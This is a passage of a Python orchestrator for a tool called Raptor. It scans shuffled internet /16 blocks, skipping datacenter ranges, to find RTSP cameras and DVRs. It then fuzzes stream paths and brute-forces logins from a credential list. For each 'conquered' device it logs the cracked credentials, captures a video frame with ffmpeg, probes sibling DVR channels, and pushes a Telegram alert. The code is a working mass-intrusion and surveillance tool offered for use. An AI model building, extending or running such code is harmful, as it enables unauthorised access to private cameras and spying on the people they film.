#!/usr/bin/env python3
"""
raptor_operator.py — Raptor pipeline orchestrator

  scout ──► validate ──► 200 ──────────────────────────► INDEX
                    └──► 401 ──► passfuzz ──► cracked ──► INDEX
                    └──► 404 ──► pathfuzz ──► 200 ──────► INDEX
                                         └──► 401 ──► passfuzz ──► cracked ──► INDEX

Each conquest also triggers:
  - DVR channel enumeration (Hikvision/Dahua/Reolink NVR siblings)
  - ffmpeg frame capture
  - Telegram notification (if BOT_TG_TK set)

Usage:
  python raptor_operator.py
  python raptor_operator.py --no-passfuzz
  python raptor_operator.py --no-pathfuzz
"""

import argparse
import asyncio
import base64
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import time
from collections import defaultdict
from datetime import datetime, timedelta, timezone
from pathlib import Path
from urllib.parse import urlparse, urlunparse, quote

from config import cfg
from workers.logger import log, log_banner, set_log_file, close_log_file
from workers.scout    import probe_block, pick_block, all_blocks_shuffled
from workers.validate import validate_host
from workers.pathfuzz import fuzz_paths
from workers.passfuzz import fuzz_creds, load_creds
from workers.notifier   import notify_conquest, notify_block_done
from workers.asn_filter import should_skip_block, asn_info as _asn_info

# ── directories ───────────────────────────────────────────────────────────────
DATA       = Path("data")
SCOUT_DIR  = DATA / "scout"
VAL_DIR    = DATA / "validate"
PATH_DIR   = DATA / "pathfuzz"
PASS_DIR   = DATA / "passfuzz"
INDEX_DIR  = DATA / "index"
FRAMES_DIR = INDEX_DIR / "frames"

STATE_FILE     = SCOUT_DIR / "state.json"
SCOUT_HITS     = SCOUT_DIR / "hits.jsonl"
VAL_RESULTS    = VAL_DIR   / "results.jsonl"
PATH_RESULTS   = PATH_DIR  / "results.jsonl"
PASS_RESULTS   = PASS_DIR  / "results.jsonl"
CONQUERED_FILE = INDEX_DIR / "conquered.json"
CREDS_FILE     = Path("creds.txt")
LOG_FILE       = DATA / "raptor.log"
_TUNE_STATE_FILE = DATA / "autotune.json"

# ── queue limits from config ──────────────────────────────────────────────────
Q_VALIDATE = cfg.Q_VALIDATE
Q_PATHFUZZ = cfg.Q_PATHFUZZ
Q_PASSFUZZ = cfg.Q_PASSFUZZ
Q_INDEX    = cfg.Q_INDEX

# ── ffmpeg setup ──────────────────────────────────────────────────────────────
_FFMPEG    = shutil.which("ffmpeg") or shutil.which("ffmpeg.exe")
_FRAME_SEM = asyncio.Semaphore(cfg.FRAME_MAX_PARALLEL)

# Brand-specific fallback paths for ffmpeg frame capture.
# Ordered by likelihood within each brand. Generic list is used when brand
# is unknown or when brand-specific paths are exhausted.
_BRAND_FALLBACKS: dict[str, list[str]] = {
    "Hikvision": [
        "/Streaming/Channels/101", "/Streaming/Channels/102",
        "/Streaming/Channels/201", "/Streaming/Channels/301",
        "/Streaming/Channels/1",
        "/ISAPI/Streaming/channels/101",
        "/h264/ch1/main/av_stream", "/h264/ch01/main/av_stream",
    ],
    "Dahua": [
        "/cam/realmonitor?channel=1&subtype=0",
        "/cam/realmonitor?channel=1&subtype=1",
        "/cam/realmonitor?channel=2&subtype=0",
        "/live", "/live/main",
    ],
    "Reolink": [
        "/h264Preview_01_main", "/h265Preview_01_main",
        "/h264Preview_01_sub",  "/h264Preview_02_main",
        "/live/main", "/0",
    ],
    "TP-Link Tapo": [
        "/stream1", "/stream2", "/video1", "/video2",
        "/live/ch00_0", "/0",
    ],
    "Axis": [
        "/axis-media/media.amp",
        "/axis-media/media.amp?videocodec=h264",
        "/mjpg/video.mjpg", "/0",
    ],
    "Samsung/Hanwha": [
        "/profile1/media.smp", "/profile2/media.smp",
        "/live/profile1", "/live",
    ],
    "Reolink": [
        "/h264Preview_01_main", "/h265Preview_01_main",
        "/h264Preview_02_main", "/0",
    ],
    "XMEye": [
        "/ch00/0", "/ch01/0", "/ch02/0",
        "/0", "/1",
    ],
    "Foscam": [
        "/videoMain", "/videoSub", "/video.cgi",
        "/0",
    ],
    "Bosch": [
        "/rtsp_tunnel", "/live.sdp",
        "/0",
    ],
}

# Generic fallbacks — tried when brand is unknown or brand-specific list fails
_FALLBACK_PATHS = [
    "/live/main", "/live", "/live/0",
    "/stream1", "/stream",
    "/Streaming/Channels/101",
    "/cam/realmonitor?channel=1&subtype=0",
    "/h264Preview_01_main",
    "/h264/ch1/main/av_stream",
    "/ch00/0", "/0", "/1",
    "/video0",
    "/onvif1",
]


def _fallbacks_for_brand(brand: str) -> list[str]:
    """Return ordered fallback paths for a given brand, then generic."""
    specific = _BRAND_FALLBACKS.get(brand, [])
    # append generic paths not already covered by the brand list
    seen = set(specific)
    generic = [p for p in _FALLBACK_PATHS if p not in seen]
    return specific + generic


def _build_capture_url(url: str, creds: dict | None) -> str:
    if not creds:
        return url
    p = urlparse(url)
    u = quote(creds.get("user", ""), safe="")
    pw = quote(creds.get("password", ""), safe="")
    netloc = f"{u}:{pw}@{p.hostname}"
    if p.port:
        netloc += f":{p.port}"
    return urlunparse(p._replace(netloc=netloc))


def _run_ffmpeg(ffmpeg: str, url: str, out: Path) -> tuple[str | None, str]:
    cmd = [
        ffmpeg, "-y",
        "-rtsp_transport",  "tcp",
        "-stimeout",        str(cfg.FRAME_FFMPEG_TIMEOUT_US),   # socket timeout µs
        "-analyzeduration", str(cfg.FRAME_FFMPEG_ANALYZE_US),   # wait for IDR
        "-probesize",       str(cfg.FRAME_FFMPEG_PROBESIZE * 1024),
        "-i",               url,
        "-frames:v", "1",
        "-vf",       f"scale={cfg.FRAME_SCALE}",
        "-q:v",      "2",
        str(out),
    ]
    try:
        r = subprocess.run(
            cmd,
            capture_output=True,
            timeout=cfg.FRAME_FFMPEG_SUBPROCESS_TIMEOUT,
        )
        if r.returncode == 0 and out.exists() and out.stat().st_size > 0:
            return str(out), ""
        raw_err = (r.stderr or b"").decode("utf-8", errors="replace")
        _ERR_KW = ("Error", "error", "Invalid", "No such", "returned", "failed",
                   "Unable", "Connection refused", "timeout", "Timeout")
        err_lines = [l.strip() for l in raw_err.split("\n") if any(kw in l for kw in _ERR_KW)]
        stderr = err_lines[-1][:200] if err_lines else raw_err[-200:]
        return None, stderr
    except subprocess.TimeoutExpired:
        return None, "subprocess timeout"
    except Exception as exc:
        return None, str(exc)


async def _capture_frame(
    url: str,
    creds: dict | None,
    frames_dir: Path,
    brand: str = "—",
) -> str | None:
    if not _FFMPEG:
        return None

    safe = url.replace("rtsp://", "").replace("/", "_").replace(":", "_")
    safe = "".join(c for c in safe if c.isalnum() or c in "_-.")[:60]
    ts   = datetime.now().strftime("%Y%m%d_%H%M%S_%f")[:19]
    out  = frames_dir / f"{safe}_{ts}.jpg"

    log("INDEX", "INFO", f"capture → {out.name}")
    try:
        async with _FRAME_SEM:
            path, reason = await asyncio.to_thread(
                _run_ffmpeg, _FFMPEG, _build_capture_url(url, creds), out
            )
        if path:
            log("INDEX", "DONE", f"frame saved → {out.name}  ({out.stat().st_size} B)")
            return path

        # Fallbacks only make sense when the path is root "/" — meaning validate
        # found the RTSP server but not a specific stream sub-path.  When the
        # path was confirmed by pathfuzz or passfuzz it is already specific;
        # a failure there is a transient connection/session issue, not a path
        # problem, so trying other paths would just waste time.
        parsed = urlparse(url)
        if parsed.path not in ("/", ""):
            log("INDEX", "WARN", f"capture FAIL {url}  brand={brand}  reason: {reason[:200]}")
            return None

        _SOFT_ERRORS = ("404", "400", "Not Found", "Bad Request", "No such file", "Invalid data")
        _HARD_ERRORS = ("Connection refused", "No route to host", "Network unreachable")
        if not any(kw in reason for kw in _SOFT_ERRORS):
            log("INDEX", "WARN", f"capture FAIL {url}  reason: {reason[:200]}")
            return None

        base  = f"rtsp://{parsed.hostname}:{parsed.port or 554}"
        tried = {parsed.path}

        for alt in _fallbacks_for_brand(brand):
            if alt in tried:
                continue
            tried.add(alt)
            alt_url = _build_capture_url(base + alt, creds)
            async with _FRAME_SEM:
                path2, reason2 = await asyncio.to_thread(_run_ffmpeg, _FFMPEG, alt_url, out)
            if path2:
                log("INDEX", "DONE", f"frame ({brand} alt {alt}) → {out.name}  ({out.stat().st_size} B)")
                return path2
            if any(kw in reason2 for kw in _HARD_ERRORS):
                break

        log("INDEX", "WARN", f"capture FAIL {url}  brand={brand}  reason: {reason[:200]}")
        return None
    except Exception as exc:
        log("INDEX", "ERROR", f"capture error: {exc}")
        return None


# ── autotune ──────────────────────────────────────────────────────────────────
async def _autotune_loop(operator: "Operator") -> None:
    """Periodically adjust scout concurrency based on observed scan rate."""
    best_rate  = 0.0
    best_conc  = operator._scout_conc
    prev_rate  = 0.0
    interval   = cfg.AUTOTUNE_INTERVAL
    min_conc   = cfg.AUTOTUNE_MIN
    max_conc   = cfg.AUTOTUNE_MAX

    # load persisted state
    if _TUNE_STATE_FILE.exists():
        try:
            ts = json.loads(_TUNE_STATE_FILE.read_text())
            best_rate = ts.get("best_rate", 0.0)
            best_conc = ts.get("best_conc", best_conc)
        except Exception:
            pass

    while not operator.stop.is_set():
        await asyncio.sleep(interval)
        if operator.stop.is_set():
            break

        sc   = operator.stats["scout"]
        rate = sc.get("last_rate", 0.0)
        to   = sc.get("last_to_pct", 0.0)
        conc = operator._scout_conc

        if rate <= 0:
            continue

        try:
            import psutil
            cpu = psutil.cpu_percent(interval=None)
            net = psutil.net_io_counters()
            tx_kb = net.bytes_sent / 1024
        except Exception:
            cpu, tx_kb = 0, 0

        reason = ""
        new_conc = conc

        if rate > best_rate:
            best_rate = rate
            best_conc = conc

        if rate < prev_rate * 0.85:
            reason = f"rate dropped {prev_rate:.0f}→{rate:.0f} IP/s"
        elif cpu < 70 and rate >= prev_rate * 0.95:
            new_conc = min(int(conc * 1.08), max_conc)
            reason   = f"rate stable {rate:.0f} IP/s + CPU {cpu:.0f}%"
        elif cpu > 85:
            new_conc = max(int(conc * 0.90), min_conc)
            reason   = f"CPU {cpu:.0f}% high"

        log("TUNE", "TUNE" if new_conc != conc else "INFO",
            f"conc={conc}"
            + (f" → \033[92m{new_conc}\033[0m" if new_conc != conc else "")
            + f"  rate={rate:.0f}/s"
            + f"  best={best_rate:.0f}/s@{best_conc}"
            + (f"  CPU={cpu:.0f}%" if cpu else "")
            + (f"  tx={tx_kb/1024:.0f}KB/s" if tx_kb else "")
            + (f"  [{reason}]" if reason else ""))

        if new_conc != conc:
            operator._scout_conc = new_conc

        prev_rate = rate

        try:
            _TUNE_STATE_FILE.write_text(
                json.dumps({"best_rate": best_rate, "best_conc": best_conc}))
        except Exception:
            pass


# ── DVR channel enumeration ───────────────────────────────────────────────────
_HK_CH_RE     = re.compile(r'/(Streaming/Channels|ISAPI/Streaming/channels)/(\d{1,2})0[12]$', re.I)
_DAHUA_CH_RE  = re.compile(r'[?&]channel=(\d{1,2})&')
_REOLINK_CH_RE = re.compile(r'/(h26[45])Preview_(\d{2})_(main|sub)$', re.I)


def _md5h(s: str) -> str:
    try:
        return hashlib.md5(s.encode(), usedforsecurity=False).hexdigest()
    except TypeError:
        return hashlib.md5(s.encode()).hexdigest()


def _make_auth(scheme: str, params: dict, user: str, pwd: str, uri: str) -> str:
    if scheme == "basic":
        return "Basic " + base64.b64encode(f"{user}:{pwd}".encode()).decode()
    realm  = params.get("realm", "")
    nonce  = params.get("nonce", "")
    opaque = params.get("opaque")
    qop    = params.get("qop", "")
    algo   = params.get("algorithm", "MD5")
    ha1    = _md5h(f"{user}:{realm}:{pwd}")
    ha2    = _md5h(f"DESCRIBE:{uri}")
    if "auth" in qop:
        nc, cn = "00000001", _md5h(os.urandom(8).hex())
        resp   = _md5h(f"{ha1}:{nonce}:{nc}:{cn}:auth:{ha2}")
        parts  = [
            f'username="{user}"', f'realm="{realm}"', f'nonce="{nonce}"',
            f'uri="{uri}"', f'response="{resp}"', "qop=auth",
            f"nc={nc}", f'cnonce="{cn}"', f"algorithm={algo}",
        ]
    else:
        resp  = _md5h(f"{ha1}:{nonce}:{ha2}")
        parts = [
            f'username="{user}"', f'realm="{realm}"', f'nonce="{nonce}"',
            f'uri="{uri}"', f'response="{resp}"', f"algorithm={algo}",
        ]
    if opaque:
        parts.append(f'opaque="{opaque}"')
    return "Digest " + ", ".join(parts)


async def _describe_path(ip: str, port: int, path: str,
                          creds: dict | None,
                          timeout: float = 4.0) -> tuple[str, str]:
    """
    Send a single DESCRIBE to ip:port/path (with optional creds).
    Returns (status_code, body).
    """
    _AUTH_RE = re.compile(r'([\w-]+)\s*=\s*(?:"([^"]*)"|([^\s,]+))')
    try:
        r, w = await asyncio.wait_for(
            asyncio.open_connection(ip, port), timeout=timeout)
    except Exception:
        return "DEAD", ""

    uri = f"rtsp://{ip}:{port}{path}"

    async def _send(auth_hdr: str | None) -> tuple[str, str]:
        cseq = 1
        req  = (f"DESCRIBE {uri} RTSP/1.0\r\n"
                f"CSeq: {cseq}\r\nUser-Agent: RaptorEnum/2.0\r\n"
                f"Accept: application/sdp\r\n")
        if auth_hdr:
            req += f"Authorization: {auth_hdr}\r\n"
        req += "\r\n"
        try:
            w.write(req.encode())
            await asyncio.wait_for(w.drain(), 1.0)
            buf = b""
            while b"\r\n\r\n" not in buf:
                chunk = await asyncio.wait_for(r.read(8192), timeout=timeout)
                if not chunk:
                    break
                buf += chunk
                if len(buf) > 65536:
                    break
            head, _, body = buf.partition(b"\r\n\r\n")
            lines = head.decode("utf-8", errors="replace").split("\r\n")
            code  = None
            hdrs: dict[str, str] = {}
            if lines and lines[0].startswith("RTSP/"):
                parts = lines[0].split(None, 2)
                if len(parts) >= 2:
                    code = parts[1]
            for ln in lines[1:]:
                if ":" in ln:
                    k, _, v = ln.partition(":")
                    hdrs[k.strip().lower()] = v.strip()
            return code or "EMPTY", body.decode("utf-8", errors="replace"), hdrs
        except Exception:
            return "DEAD", "", {}

    try:
        code, body, hdrs = await _send(None)
        if code == "200":
            return code, body

        if code == "401" and creds:
            # parse challenge
            www = hdrs.get("www-authenticate", "")
            scheme_m = re.match(r'(Basic|Digest)\s*', www, re.I)
            if scheme_m:
                scheme = scheme_m.group(1).lower()
                params: dict[str, str] = {}
                for m in _AUTH_RE.finditer(www[scheme_m.end():]):
                    params[m.group(1).lower()] = (m.group(2) if m.group(2) is not None
                                                  else m.group(3))
                auth = _make_auth(scheme, params, creds["user"], creds["password"], uri)
                code2, body2, _ = await _send(auth)
                return code2 or "EMPTY", body2

        return code or "DEAD", body
    finally:
        w.close()
        try:
            await w.wait_closed()
        except Exception:
            pass


async def _enum_dvr_channels(entry: dict, index_q: asyncio.Queue) -> None:
    """
    After conquering a camera on a DVR channel path, probe sibling channels.
    Hikvision /Streaming/Channels/N01, Dahua channel=N, Reolink h264Preview_NN_.
    Adds working channels as new conquest entries into index_q.
    """
    ip    = entry["ip"]
    port  = entry["port"]
    url   = entry.get("stream_url", "")
    creds = entry.get("creds")

    parsed   = urlparse(url)
    path     = parsed.path
    siblings: list[str] = []  # list of paths to probe

    # Hikvision /Streaming/Channels/101 or /ISAPI/Streaming/channels/101
    m = _HK_CH_RE.search(path)
    if m:
        prefix   = path[:m.start()]
        api_base = m.group(1)
        subtype  = m.group(0)[-1]  # '1' (main) or '2' (sub)
        for ch in range(1, 17):
            sibling = f"{prefix}/{api_base}/{ch}0{subtype}"
            if sibling.lower() != path.lower():
                siblings.append(sibling)

    # Dahua /cam/realmonitor?channel=N&subtype=0
    if not siblings:
        m2 = _DAHUA_CH_RE.search(url)
        if m2:
            current_ch = int(m2.group(1))
            for ch in range(1, 17):
                if ch != current_ch:
                    sibling_url = re.sub(r'channel=\d+', f'channel={ch}', url)
                    siblings.append(sibling_url)  # full URL for Dahua

    # Reolink /h264Preview_01_main
    if not siblings:
        m3 = _REOLINK_CH_RE.search(path)
        if m3:
            codec   = m3.group(1)
            subtype = m3.group(3)
            current = int(m3.group(2))
            for ch in range(1, 17):
                if ch != current:
                    siblings.append(f"/{codec}Preview_{ch:02d}_{subtype}")

    if not siblings:
        return

    log("INDEX", "INFO",
        f"{ip}:{port}  DVR enum: testing {len(siblings)} sibling channels")

    found = 0
    for sibling in siblings:
        # For Dahua full URLs, extract path
        if sibling.startswith("rtsp://") or sibling.startswith("/cam/realmonitor"):
            check_path = urlparse(sibling).path + "?" + urlparse(sibling).query
            check_path = check_path.rstrip("?")
        else:
            check_path = sibling

        code, body = await _describe_path(ip, port, check_path, creds)
        has_sdp = "v=0" in body or "m=video" in body or "m=audio" in body

        if code == "200" and has_sdp:
            sibling_url = (sibling if sibling.startswith("rtsp://")
                           else f"rtsp://{ip}:{port}{sibling}")
            sibling_entry = {
                "ip":         ip,
                "port":       port,
                "source":     "dvr_enum",
                "stream_url": sibling_url,
                "creds":      creds,
                "sdp":        True,
                "server":     entry.get("server"),
                "realm":      entry.get("realm"),
                "ts":         datetime.now(timezone.utc).isoformat(),
            }
            await index_q.put(sibling_entry)
            found += 1
            log("INDEX", "HIT",
                f"★ DVR channel  {ip}:{port}  {check_path}")
        elif code == "DEAD":
            break  # host gone

    if found:
        log("INDEX", "DONE", f"{ip}:{port}  DVR enum: +{found} channels")


# ── operator ──────────────────────────────────────────────────────────────────
class Operator:
    def __init__(self, args):
        self.args = args
        self.stop = asyncio.Event()

        self._scout_conc = args.scout_conc

        self.validate_q = asyncio.Queue(maxsize=Q_VALIDATE)
        self.pathfuzz_q = asyncio.Queue(maxsize=Q_PATHFUZZ)
        self.passfuzz_q = asyncio.Queue(maxsize=Q_PASSFUZZ)
        self.index_q    = asyncio.Queue(maxsize=Q_INDEX)

        self.scanned_blocks: set[str] = set()
        self.creds: list[tuple[str, str]] = []
        self.conquered: list[dict] = []
        self._conquered_keys: set[str] = set()

        self.stats: dict[str, dict] = {
            s: defaultdict(int)
            for s in ("scout", "validate", "pathfuzz", "passfuzz", "index")
        }

        self._fh: dict[str, object] = {}
        self._start_time = time.monotonic()

    # ── state ──────────────────────────────────────────────────────────────────
    def _load_state(self):
        if STATE_FILE.exists():
            d = json.loads(STATE_FILE.read_text(encoding="utf-8"))
            self.scanned_blocks = set(d.get("blocks", []))
            log("OPERATOR", "INFO",
                f"Resumed state — {len(self.scanned_blocks)} /16 blocks already done")

    def _save_state(self):
        STATE_FILE.write_text(
            json.dumps({"blocks": sorted(self.scanned_blocks)}, ensure_ascii=False),
            encoding="utf-8")

    def _load_conquered(self):
        if CONQUERED_FILE.exists():
            d   = json.loads(CONQUERED_FILE.read_text(encoding="utf-8"))
            raw = d.get("entries", [])
            seen: set = set()
            self.conquered = []
            for e in raw:
                k = f"{e['ip']}:{e['port']}"
                if k not in seen:
                    seen.add(k)
                    self.conquered.append(e)
            self._conquered_keys = seen
            dupes = len(raw) - len(self.conquered)
            msg = f"Loaded {len(self.conquered)} existing conquered entries"
            if dupes:
                msg += f"  (removed {dupes} duplicates)"
            log("OPERATOR", "INFO", msg)
        else:
            self._conquered_keys = set()

    def _save_conquered(self):
        CONQUERED_FILE.write_text(
            json.dumps(
                {"ts": datetime.now(timezone.utc).isoformat(),
                 "total": len(self.conquered),
                 "entries": self.conquered},
                indent=2, ensure_ascii=False),
            encoding="utf-8")

    # ── scout loop ─────────────────────────────────────────────────────────────
    async def _scout_loop(self):
        log("OPERATOR", "INFO", "Scout loop starting")
        block_list = all_blocks_shuffled()
        log("OPERATOR", "INFO",
            f"Block list ready — {len(block_list):,} valid /16 blocks shuffled")
        for a, b in block_list:
            if self.stop.is_set():
                break
            if f"{a}.{b}" in self.scanned_blocks:
                continue

            skip, reason = should_skip_block(a, b)
            if skip:
                self.scanned_blocks.add(f"{a}.{b}")
                self._save_state()
                log("SCOUT", "SKIP", f"Block {a}.{b}.0.0/16  {reason}  [datacenter ASN]")
                continue

            await probe_block(
                a, b,
                out_queue    = self.validate_q,
                hits_file    = self._fh["scout_hits"],
                stats_global = self.stats["scout"],
                concurrency  = self._scout_conc,
            )
            self.scanned_blocks.add(f"{a}.{b}")
            self._save_state()

            sc = self.stats["scout"]
            log("OPERATOR", "INFO",
                f"Block {a}.{b}.0.0/16 done — "
                f"{sc.get('blocks',0)} blocks  "
                f"{sc.get('hits',0)} total hits  "
                f"validate_q={self.validate_q.qsize()}")

            asyncio.create_task(notify_block_done(
                cidr      = f"{a}.{b}.0.0/16",
                asn_info  = _asn_info(f"{a}.{b}.0.1"),
                elapsed_s = sc.get("last_elapsed", 0),
                block_open= sc.get("last_open",    0),
                block_hits= sc.get("last_hits",    0),
                to_pct    = sc.get("last_to_pct",  0),
                rate      = sc.get("last_rate",    0),
                stats     = self.stats,
                uptime_s  = time.monotonic() - self._start_time,
            ))

    # ── validate loop ──────────────────────────────────────────────────────────
    async def _validate_worker(self):
        while not self.stop.is_set():
            try:
                hit = await asyncio.wait_for(self.validate_q.get(), timeout=2.0)
            except asyncio.TimeoutError:
                continue

            brand = hit.get("brand_hint", "—")
            try:
                result = await validate_host(hit["ip"], hit["port"],
                                             brand_hint=brand)
            except Exception as exc:
                log("VALIDATE", "ERROR", f"{hit['ip']}:{hit['port']}  unhandled: {exc}")
                self.stats["validate"]["errors"] += 1
                continue
            finally:
                self.validate_q.task_done()

            self.stats["validate"][result["status"]] += 1
            self.stats["validate"]["total"] += 1

            self._fh["val_results"].write(json.dumps(result, ensure_ascii=False) + "\n")
            self._fh["val_results"].flush()

            if result["status"] == "200":
                await self.index_q.put(_conquered_entry(result, source="validate"))
            elif result["status"] == "401" and not self.args.no_passfuzz:
                await self.passfuzz_q.put({
                    "ip": hit["ip"], "port": hit["port"],
                    "paths_401": [result["path"]] if result["path"] else ["/"],
                    "realm": result["realm"], "source": "validate",
                    "brand_hint": brand,
                })
            elif result["status"] in ("404", "400") and not self.args.no_pathfuzz:
                # 400 = server exists but rejects root; treat same as 404 → pathfuzz
                await self.pathfuzz_q.put({
                    "ip": hit["ip"], "port": hit["port"], "source": "validate",
                    "brand_hint": brand,
                })

    # ── pathfuzz loop ──────────────────────────────────────────────────────────
    async def _pathfuzz_worker(self):
        while not self.stop.is_set():
            try:
                task = await asyncio.wait_for(self.pathfuzz_q.get(), timeout=2.0)
            except asyncio.TimeoutError:
                continue

            ip, port  = task["ip"], task["port"]
            brand     = task.get("brand_hint", "—")
            try:
                result = await fuzz_paths(ip, port, brand_hint=brand)
            except Exception as exc:
                log("PATHFUZZ", "ERROR", f"{ip}:{port}  unhandled: {exc}")
                self.stats["pathfuzz"]["errors"] += 1
                continue
            finally:
                self.pathfuzz_q.task_done()

            self.stats["pathfuzz"][result["status"]] += 1
            self.stats["pathfuzz"]["total"] += 1

            self._fh["path_results"].write(json.dumps(result, ensure_ascii=False) + "\n")
            self._fh["path_results"].flush()

            if result["status"] == "found_200":
                await self.index_q.put(_conquered_entry(result, source="pathfuzz"))
            if result["paths_401"] and not self.args.no_passfuzz:
                await self.passfuzz_q.put({
                    "ip": ip, "port": port,
                    "paths_401": result["paths_401"], "source": "pathfuzz",
                    "brand_hint": brand,
                })

    # ── passfuzz loop ──────────────────────────────────────────────────────────
    async def _passfuzz_worker(self):
        if not self.creds:
            log("OPERATOR", "WARN", "No creds loaded — passfuzz workers idle")
            while not self.stop.is_set():
                await asyncio.sleep(5)
            return

        while not self.stop.is_set():
            try:
                task = await asyncio.wait_for(self.passfuzz_q.get(), timeout=2.0)
            except asyncio.TimeoutError:
                continue

            ip, port  = task["ip"], task["port"]
            paths     = task.get("paths_401", ["/"])
            brand     = task.get("brand_hint", "—")
            try:
                result = await fuzz_creds(ip, port, paths, self.creds,
                                          brand_hint=brand)
            except Exception as exc:
                log("PASSFUZZ", "ERROR", f"{ip}:{port}  unhandled: {exc}")
                self.stats["passfuzz"]["errors"] += 1
                continue
            finally:
                self.passfuzz_q.task_done()

            self.stats["passfuzz"][result["status"]] += 1
            self.stats["passfuzz"]["total"] += 1

            self._fh["pass_results"].write(json.dumps(result, ensure_ascii=False) + "\n")
            self._fh["pass_results"].flush()

            if result["status"] == "cracked":
                await self.index_q.put(_conquered_entry(result, source="passfuzz"))

    # ── index loop ─────────────────────────────────────────────────────────────
    async def _index_loop(self):
        while not self.stop.is_set():
            try:
                entry = await asyncio.wait_for(self.index_q.get(), timeout=2.0)
            except asyncio.TimeoutError:
                continue

            # dedup by ip:port
            key = f"{entry['ip']}:{entry['port']}"
            if key in self._conquered_keys:
                log("INDEX", "WARN", f"Duplicate conquest skipped: {key}")
                self.index_q.task_done()
                continue
            self._conquered_keys.add(key)

            self.conquered.append(entry)
            self.stats["index"]["total"] += 1
            self._save_conquered()
            self.index_q.task_done()

            creds_str = ""
            if entry.get("creds"):
                c = entry["creds"]
                creds_str = f"  creds={c['user']}:{c['password']}"
            log("INDEX", "HIT",
                f"★ CONQUERED [{entry['source'].upper():8s}] "
                f"{entry['ip']}:{entry['port']}  "
                f"url={entry.get('stream_url', '?')}"
                f"{creds_str}")

            from workers.brand import detect_brand as _brand_fn
            brand = _brand_fn(
                server=entry.get("server")     or "",
                url   =entry.get("stream_url") or "",
                realm =entry.get("realm")      or "",
                user  =(entry.get("creds") or {}).get("user", ""),
                pwd   =(entry.get("creds") or {}).get("password", ""),
            )
            if _FFMPEG and "video" in entry.get("media_type", "video"):
                frame = await _capture_frame(
                    entry["stream_url"], entry.get("creds"), FRAMES_DIR, brand=brand)
                if frame:
                    entry["frame"] = frame
                    self._save_conquered()

            # Telegram notification
            try:
                await notify_conquest(entry)
            except Exception as exc:
                log("INDEX", "WARN", f"Telegram notify error: {exc}")

            # DVR channel enumeration (non-blocking spawn)
            asyncio.create_task(
                _enum_dvr_channels(entry, self.index_q),
                name=f"dvr_enum_{key}"
            )

    # ── stats banner ───────────────────────────────────────────────────────────
    async def _stats_printer(self):
        while not self.stop.is_set():
            await asyncio.sleep(cfg.STATS_INTERVAL)
            self._print_stats()

    def _print_stats(self):
        elapsed = time.monotonic() - self._start_time
        td      = timedelta(seconds=int(elapsed))
        sc, va, pf, pw, ix = (
            self.stats["scout"], self.stats["validate"],
            self.stats["pathfuzz"], self.stats["passfuzz"],
            self.stats["index"],
        )
        rate = sc.get("last_rate", sc.get("total", 0) / elapsed) if elapsed > 0 else 0

        log_banner([
            f"RAPTOR OPERATOR  {datetime.now().strftime('%H:%M:%S')}  uptime={td}",
            "",
            f"  SCOUT     blocks={sc.get('blocks', 0)}"
            f"  probed={sc.get('total', 0):,}"
            f"  rate={rate:.0f}/s"
            f"  hits={sc.get('hits', 0)}"
            f"  →q={self.validate_q.qsize()}",
            f"  VALIDATE  total={va.get('total', 0)}"
            f"  200={va.get('200', 0)}"
            f"  401={va.get('401', 0)}"
            f"  404={va.get('404', 0)}"
            f"  down={va.get('down', 0)}"
            f"  →q_path={self.pathfuzz_q.qsize()}"
            f"  →q_pass={self.passfuzz_q.qsize()}",
            f"  PATHFUZZ  total={pf.get('total', 0)}"
            f"  found200={pf.get('found_200', 0)}"
            f"  found401={pf.get('found_401', 0)}"
            f"  nopath={pf.get('no_path', 0)}",
            f"  PASSFUZZ  total={pw.get('total', 0)}"
            f"  cracked={pw.get('cracked', 0)}"
            f"  nocreds={pw.get('no_creds', 0)}",
            f"  INDEX     conquered={ix.get('total', 0)}"
            f"  → {CONQUERED_FILE}",
        ])

    # ── run ────────────────────────────────────────────────────────────────────
    async def run(self):
        for d in (SCOUT_DIR, VAL_DIR, PATH_DIR, PASS_DIR, INDEX_DIR, FRAMES_DIR):
            d.mkdir(parents=True, exist_ok=True)

        set_log_file(LOG_FILE)
        self._load_state()
        self._load_conquered()

        if CREDS_FILE.exists():
            self.creds = load_creds(str(CREDS_FILE))
            log("OPERATOR", "INFO", f"Loaded {len(self.creds)} credentials")
        else:
            log("OPERATOR", "WARN", "creds.txt not found — passfuzz disabled")

        self._fh = {
            "scout_hits":   open(SCOUT_HITS,  "a", encoding="utf-8"),
            "val_results":  open(VAL_RESULTS, "a", encoding="utf-8"),
            "path_results": open(PATH_RESULTS,"a", encoding="utf-8"),
            "pass_results": open(PASS_RESULTS,"a", encoding="utf-8"),
        }

        log_banner([
            "RAPTOR OPERATOR  —  pipeline starting",
            f"  Scout concurrency : {self._scout_conc}",
            f"  Validate workers  : {self.args.val_conc}",
            f"  PathFuzz workers  : {self.args.path_conc}",
            f"  PassFuzz workers  : {self.args.pass_conc}",
            f"  PassFuzz enabled  : {not self.args.no_passfuzz}",
            f"  PathFuzz enabled  : {not self.args.no_pathfuzz}",
            f"  Credentials       : {len(self.creds)}",
            f"  State             : {STATE_FILE}",
            f"  Conquered         : {CONQUERED_FILE}",
            f"  ffmpeg            : {_FFMPEG or 'NOT FOUND — no frames'}",
            "  Press Ctrl+C to stop gracefully",
        ])

        tasks = [
            asyncio.create_task(self._scout_loop(), name="scout"),
            *[asyncio.create_task(self._validate_worker(), name=f"validate-{i}")
              for i in range(self.args.val_conc)],
            *[asyncio.create_task(self._pathfuzz_worker(), name=f"pathfuzz-{i}")
              for i in range(self.args.path_conc)],
            *[asyncio.create_task(self._passfuzz_worker(), name=f"passfuzz-{i}")
              for i in range(self.args.pass_conc)],
            asyncio.create_task(self._index_loop(), name="index"),
            asyncio.create_task(self._stats_printer(), name="stats"),
            asyncio.create_task(_autotune_loop(self), name="autotune"),
        ]

        try:
            await asyncio.gather(*tasks)
        except asyncio.CancelledError:
            pass
        finally:
            for fh in self._fh.values():
                try:
                    fh.close()
                except Exception:
                    pass
            self._save_state()
            self._save_conquered()
            self._print_stats()
            close_log_file()
            log("OPERATOR", "INFO", "Shutdown complete.")


# ── helpers ───────────────────────────────────────────────────────────────────
def _conquered_entry(result: dict, source: str) -> dict:
    ip   = result["ip"]
    port = result["port"]

    if source == "validate":
        url = f"rtsp://{ip}:{port}{result.get('path', '/')}"
    elif source == "pathfuzz":
        p   = (result.get("paths_200") or ["/"])[0]
        url = f"rtsp://{ip}:{port}{p}"
    elif source == "passfuzz":
        wc  = result.get("working_creds", [{}])
        p   = (wc[0].get("paths_200") or ["/"])[0] if wc else "/"
        url = f"rtsp://{ip}:{port}{p}"
    else:
